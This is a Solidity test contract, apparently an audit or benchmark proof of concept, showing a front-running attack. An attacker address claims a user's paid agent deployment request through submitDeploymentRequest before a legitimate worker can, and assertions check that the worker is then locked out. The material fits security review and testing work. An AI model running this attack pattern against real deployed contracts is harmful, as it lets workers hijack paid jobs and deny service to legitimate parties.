// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L09_r1 is ExhibitHarness {
    address internal constant USER = address(0xB0B);
    address internal constant LEGIT_WORKER = address(0xC0FFEE);
    address internal constant ATTACKER = address(0xBAD);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(USER, 1000e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createPaidRequest(bytes32 pid) private returns (bytes32 req) {
        vm.prank(USER);
        req = blueprint.createAgentWithToken(
            pid,
            "base64Proposal",
            address(0),
            "https://server.example",
            address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupPayment();

        // Before attack: a legitimate worker can claim a fresh deployment request.
        bytes32 pid1 = bytes32(uint256(1));
        bytes32 req1 = _createPaidRequest(pid1);

        vm.startPrank(LEGIT_WORKER);
        bool okBefore = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        vm.stopPrank();
        assertTrue(okBefore, "legitimate worker could not claim before attack");

        // Attack: malicious worker claims a fresh deployment request first.
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req2 = _createPaidRequest(pid2);

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        // After attack: the legitimate worker cannot claim the fresh request.
        vm.startPrank(LEGIT_WORKER);
        bool okAfter = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        vm.stopPrank();
        assertFalse(okAfter, "legitimate worker claimed request after attacker pickup");
    }
}
